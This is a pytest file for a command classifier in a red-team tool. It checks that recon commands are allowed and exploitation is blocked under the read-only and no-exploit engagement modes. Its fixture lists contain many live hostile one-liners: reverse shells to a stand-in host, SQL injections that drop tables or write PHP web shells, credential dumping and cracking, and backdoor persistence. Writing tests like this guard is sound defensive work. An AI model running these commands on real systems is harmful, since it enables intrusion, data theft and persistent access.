"""The engagement-mode command classifier in scope.py (issue #411)."""

import pytest
from redcell_core.engine.scope import engagement_block, engagement_block_msf

RECON = [
    "curl -s http://t.example/",
    "curl -sk -X POST -d 'user=a&pass=b' https://t.example/login",
    "curl -s 'http://t.example/item?id=1%27'",
    "curl -s 'http://t.example/ping?host=127.0.0.1;id'",
    "nmap -sV -sC -p- -T4 10.0.0.5",
    "nuclei -u http://t.example -severity high,critical",
    "ffuf -w /usr/share/wordlists/dirb/common.txt -u http://t.example/FUZZ",
    "gobuster dir -u http://t.example -w common.txt",
    "sqlmap -u 'http://t.example/item?id=1' --batch --level 2",
    "sqlmap -u 'http://t.example/item?id=1' --batch --dbs",
    "whatweb http://t.example",
    "nikto -h http://t.example",
    "echo '10.0.0.5 t.thm' >> /etc/hosts",
    "cat /etc/hosts",
    "searchsploit apache 2.4.49",
    "nc -zv 10.0.0.5 22",
    "nc -nv 10.0.0.5 25",
    "grep -ri password /root/assessment",
    "smbclient -L //10.0.0.5 -N",
    "curl -s https://t.example/api/users -H 'Authorization: Bearer x'",
    "crontab -l",
    "ssh-keyscan 10.0.0.5",
    "curl -s -d 'name=john' http://t.example/search",
    "wget -q -O- http://t.example/robots.txt",
    "dig +short t.example",
]


@pytest.mark.parametrize("command", RECON)
@pytest.mark.parametrize("mode", ["read_only", "no_exploit"])
def test_recon_is_allowed(command, mode):
    assert engagement_block(command, mode) is None


BOTH = [
    "bash -c 'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1'",
    "curl 'http://t.example/ping?host=x%3Bbash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.0.0.9%2F4444%200%3E%261'",
    "nc -e /bin/sh 10.0.0.9 4444",
    "ncat 10.0.0.9 4444 --exec /bin/bash",
    "nc -lvnp 4444",
    "ncat -l 4444",
    "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.9 4444 >/tmp/f",
    "socat tcp-listen:4444 -",
    "socat TCP:10.0.0.9:4444 EXEC:/bin/bash",
    "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.9\",4444));os.dup2(s.fileno(),0)'",
    "php -r '$sock=fsockopen(\"10.0.0.9\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.0.9 LPORT=4444 -f elf -o s",
    "msfconsole -q -x 'use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS 10.0.0.5; run'",
    "python3 exploit.py http://t.example",
    "sqlmap -u 'http://t.example/item?id=1' --batch --os-shell",
    "sqlmap -u 'http://t.example/item?id=1' --os-cmd id",
    "sqlmap -u 'http://t.example/item?id=1' --file-write shell.php --file-dest /var/www/html/s.php",
    "sqlmap -u 'http://t.example/item?id=1' -D app -T users --dump --batch",
    "sqlmap -u 'http://t.example/item?id=1' --dump-all",
    "sqlmap -u 'http://t.example/item?id=1' --passwords",
    "sqlmap -u 'http://t.example/item?id=1' --sql-shell",
    "curl \"http://t.example/item?id=1 UNION SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/s.php'\"",
    "curl 'http://t.example/item?id=1;UPDATE users SET role=admin WHERE id=1'",
    "curl 'http://t.example/item?id=1%3BDROP%20TABLE%20users'",
    "curl 'http://t.example/item?id=1;INSERT/**/INTO/**/users VALUES(1)'",
    "mysql -h 10.0.0.5 -u root -e 'DELETE FROM sessions'",
    "curl -F 'file=@shell.php' http://t.example/upload",
    "curl -F \"avatar=@/tmp/cmd.jsp;type=image/png\" http://t.example/profile",
    "echo '<?php system($_GET[\"c\"]); ?>' > /tmp/s.php",
    "john --wordlist=rockyou.txt hashes.txt",
    "hashcat -m 0 hashes.txt rockyou.txt",
    "sshpass -p 'Summer2024' ssh admin@10.0.0.5 id",
    "echo 'ssh-rsa AAAA' >> /root/.ssh/authorized_keys",
    "(crontab -l; echo '* * * * * /tmp/x') | crontab -",
    "useradd -m backdoor",
    "impacket-psexec admin:pass@10.0.0.5",
    "secretsdump.py admin@10.0.0.5",
    "evil-winrm -i 10.0.0.5 -u admin -p pass",
    "nxc smb 10.0.0.0/24 -u admin -p pass -x whoami",
    "chisel client 10.0.0.9:8000 R:socks",
    "ssh -D 1080 user@10.0.0.5",
]


@pytest.mark.parametrize("command", BOTH)
@pytest.mark.parametrize("mode", ["read_only", "no_exploit"])
def test_exploitation_is_blocked_in_both_modes(command, mode):
    reason = engagement_block(command, mode)
    assert reason, command
    assert "\u2014" not in reason


READ_ONLY_ONLY = [
    "hydra -l admin -P rockyou.txt ssh://10.0.0.5",
    "medusa -h 10.0.0.5 -u admin -P list.txt -M ssh",
    "patator ssh_login host=10.0.0.5 user=admin password=FILE0 0=list.txt",
    "sqlmap -u 'http://t.example/item?id=1' --batch --risk=3 --level 5",
    "curl -X PUT --data 'x' http://t.example/api/users/1",
    "curl -s -X DELETE http://t.example/api/users/1",
    "curl --request PATCH -d '{}' http://t.example/api/users/1",
    "curl -F 'doc=@report.pdf' http://t.example/upload",
    "curl -T notes.txt http://t.example/dav/",
    "wget --method=PUT --body-data=x http://t.example/dav/x",
    "smbclient //10.0.0.5/share -N -c 'put test.txt'",
    "nxc smb 10.0.0.5 -u users.txt -p passwords.txt",
]


@pytest.mark.parametrize("command", READ_ONLY_ONLY)
def test_state_changing_probes_blocked_only_in_read_only(command):
    assert engagement_block(command, "read_only"), command
    assert engagement_block(command, "no_exploit") is None, command


DEV_TCP_SHELLS = [
    "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1",
    "exec 3<>/dev/tcp/10.0.0.9/4444; sh -i <&3 >&3 2>&3",
    "exec 5<>/dev/tcp/10.0.0.9/4444; cat <&5 | while read l; do $l 2>&5 >&5; done",
    "0<&196;exec 196<>/dev/tcp/10.0.0.9/4444; sh <&196 >&196 2>&196",
    "exec 3<>/dev/tcp/10.0.0.9/4444; /bin/sh -i 0<&3 1>&3 2>&3",
    "/bin/bash -c '/bin/sh -i >& /dev/udp/10.0.0.9/53 0>&1'",
    "exec 3<>/dev/tcp/10.0.0.9/4444; while read c; do eval \"$c\"; done <&3",
    "cat < /dev/tcp/10.0.0.9/4444 | bash",
    "exec 3<>/dev/tcp/10.0.0.9/4444; exec /bin/sh 0<&3 1>&3",
    "nohup bash -c 'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1' &",
    "exec 3<>/dev/tcp/10.0.0.9/4444; python3 -c 'import pty; pty.spawn(\"/bin/sh\")' <&3 >&3",
    "bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.0.0.9%2F4444%200%3E%261",
    "curl 'http://t.example/ping?ip=1%3Bexec%205%3C%3E%2Fdev%2Ftcp%2F10.0.0.9%2F4444%3Bsh%20%3C%265%20%3E%265'",
    "curl \"http://t.example/ping?ip=1;bash -c 'bash -i >& /dev/tcp/10.0.0.9/4444 0>&1'\"",
    "echo 'unbalanced; bash -i >& /dev/tcp/10.0.0.9/4444 0>&1",
]


@pytest.mark.parametrize("command", DEV_TCP_SHELLS)
@pytest.mark.parametrize("mode", ["read_only", "no_exploit"])
def test_dev_tcp_shells_are_blocked(command, mode):
    assert engagement_block(command, mode) == "a reverse shell one-liner (/dev/tcp redirect)", command


DEV_TCP_RECON = [
    "exec 3<>/dev/tcp/10.0.0.5/22; head -c 64 <&3",
    "timeout 2 bash -c 'echo > /dev/tcp/10.0.0.5/22' && echo open",
    "cat < /dev/tcp/10.0.0.5/22",
    "exec 3<>/dev/tcp/10.0.0.5/80; echo -e \"GET / HTTP/1.0\\r\\n\" >&3; cat <&3",
    "echo -e \"GET / HTTP/1.0\\r\\n\" >&3; cat <&3",
    "for p in 22 80 443; do timeout 1 bash -c \"echo > /dev/tcp/10.0.0.5/$p\" 2>/dev/null && echo \"$p open\"; done",
    "timeout 3 cat < /dev/tcp/10.0.0.5/21 | head -n 1",
    "exec 3<>/dev/tcp/10.0.0.5/80; printf 'HEAD / HTTP/1.0\\r\\n\\r\\n' >&3; timeout 3 cat <&3; exec 3>&-",
]


@pytest.mark.parametrize("command", DEV_TCP_RECON)
@pytest.mark.parametrize("mode", ["read_only", "no_exploit"])
def test_dev_tcp_banner_grabs_are_allowed(command, mode):
    assert engagement_block(command, mode) is None, command


@pytest.mark.parametrize("command", BOTH + READ_ONLY_ONLY + DEV_TCP_SHELLS)
def test_full_mode_never_blocks(command):
    assert engagement_block(command, "full") is None


@pytest.mark.parametrize("module,read_only,no_exploit", [
    ("exploit/unix/ftp/vsftpd_234_backdoor", True, True),
    ("post/multi/gather/env", True, True),
    ("auxiliary/admin/http/tomcat_administration", True, True),
    ("auxiliary/scanner/ssh/ssh_login", True, False),
    ("auxiliary/scanner/http/http_version", False, False),
    ("auxiliary/scanner/smb/smb_version", False, False),
])
def test_msf_modules(module, read_only, no_exploit):
    assert bool(engagement_block_msf(module, "read_only")) is read_only
    assert bool(engagement_block_msf(module, "no_exploit")) is no_exploit
    assert engagement_block_msf(module, "full") is None
